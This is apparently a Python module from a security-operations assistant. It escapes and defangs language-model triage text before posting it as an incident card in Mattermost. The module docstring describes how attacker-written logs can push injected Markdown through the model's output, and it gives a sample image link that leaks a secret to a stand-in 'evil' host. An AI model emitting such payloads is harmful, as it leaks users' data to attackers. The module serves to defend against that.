"""What the bot posts. Model text is untrusted: it is escaped before it reaches Mattermost.

The model read attacker-written logs, so its words may carry Markdown an attacker chose: an
image whose URL leaks data when the client fetches it (``![x](https://evil/?q=secret)``), a
link that looks like a runbook, ``@channel`` to wake everyone, a heading or a table that
imitates the bot's own layout. ``safe()`` makes every such text literal; only this module writes
Markdown. The incident's own indicators are defanged (``evil[.]example``), as in SOC reports.
"""

from __future__ import annotations

import re
from collections.abc import Iterable, Mapping, Sequence
from typing import Any

from soc_assistant.correlation import Incident
from soc_assistant.intel import defang
from soc_assistant.triage import Triage

# Inline Markdown and Mattermost syntax: emphasis, code, links and images, tables, hashtags,
# mentions (@channel, ~channel), LaTeX. Text is joined on one line, so block syntax cannot start.
_MARKDOWN = re.compile(r"([\\`*_\[\]()!|<>~@#$])")
_SCHEME = re.compile(r"\b(https?|ftp|file|data|javascript)(:)", re.IGNORECASE)
# Anything a client could auto-link: dotted names ending in a letter label.
_DOTTED = re.compile(r"\b(?:[a-z0-9-]+\.)+[a-z]{2,63}\b", re.IGNORECASE)
SEVERITY_ICON = {"critical": "🔴", "high": "🟠", "medium": "🟡", "low": "🟢", "info": "⚪"}
POLICY_LABEL = {
    "auto": "automatic",
    "approval": "one analyst",
    "two_person": "two people, one lead",
    "deny": "refused by policy",
}


def safe(text: str, indicators: Iterable[str] = (), limit: int = 600) -> str:
    """Untrusted text made literal: indicators defanged, links broken, Markdown escaped."""
    text = " ".join(str(text).split())  # no line breaks: no block Markdown, no fake new post
    if len(text) > limit:
        text = text[: limit - 1] + "…"
    for value in sorted(set(indicators), key=len, reverse=True):
        if value and value in text:
            text = text.replace(value, defang(value))
    text = _SCHEME.sub(lambda m: m.group(1).replace("t", "x") + "[:]", text)
    text = _DOTTED.sub(lambda m: m.group(0).replace(".", "[.]"), text)
    text = _MARKDOWN.sub(r"\\\1", text)
    # The server finds mentions in the raw text, escapes or not: a zero-width space breaks them.
    return text.replace("@", "@\u200b").replace("~", "~\u200b")


def indicators(incident: Incident) -> list[str]:
    """Values to defang wherever they appear: addresses, domains, URLs."""
    return [e.value for e in incident.entities if e.kind in ("ip", "domain", "url")]


def triage_card(
    incident: Incident, triage: Triage, actions: Sequence[Mapping[str, Any]], model: str
) -> str:
    """The root post of the incident's thread."""
    iocs = indicators(incident)

    def s(text: str, limit: int = 600) -> str:
        return safe(text, iocs, limit)

    icon = SEVERITY_ICON.get(str(incident.severity), "⚪")
    lines = [
        f"#### {icon} {incident.id} · {incident.severity} · {triage.classification}",
        f"**Hosts** {', '.join(s(h, 80) for h in incident.hosts)} · "
        f"**Window** {incident.start:%Y-%m-%d %H:%M} to {incident.end:%H:%M} UTC · "
        f"**ATT&CK** {', '.join(triage.techniques) or 'none'}",
        "",
        f"> {s(triage.summary, 1200)}",
    ]
    if triage.injection_warning:
        lines += ["", f"⚠️ **Possible prompt injection**: {s(triage.injection_warning)}"]
    if triage.classification_note:
        lines += ["", f"**Note**: {s(triage.classification_note)}"]
    if triage.hypotheses:
        lines += ["", "**Hypotheses**"]
        lines += [f"{n}. {s(h.statement, 300)}" for n, h in enumerate(triage.hypotheses, 1)]
    lines += [
        "",
        "**Proposed response**: nothing runs without the decision the policy asks for.",
        "",
        "| # | Phase | Action | Target | Risk | Who decides |",
        "|---|---|---|---|---|---|",
    ]
    for action in actions:
        lines.append(
            f"| {action['step']} | {action['phase']} | {s(action['action'], 240)} | "
            f"{s(action['target'], 80)} | {action['risk']} | "
            f"{POLICY_LABEL.get(action['policy'], action['policy'])} |"
        )
    if triage.guardrail_notes:
        lines += ["", "**Guardrails**"]
        lines += [f"* {s(note, 300)}" for note in triage.guardrail_notes]
    kept = triage.grounding.checked - len(triage.grounding.dropped)
    lines += [
        "",
        f"_Model {s(model, 80)} · grounding {kept}/{triage.grounding.checked} · "
        f"{len(triage.investigation)} lookup(s) · reply in this thread to ask about the incident._",
    ]
    return "\n".join(lines)
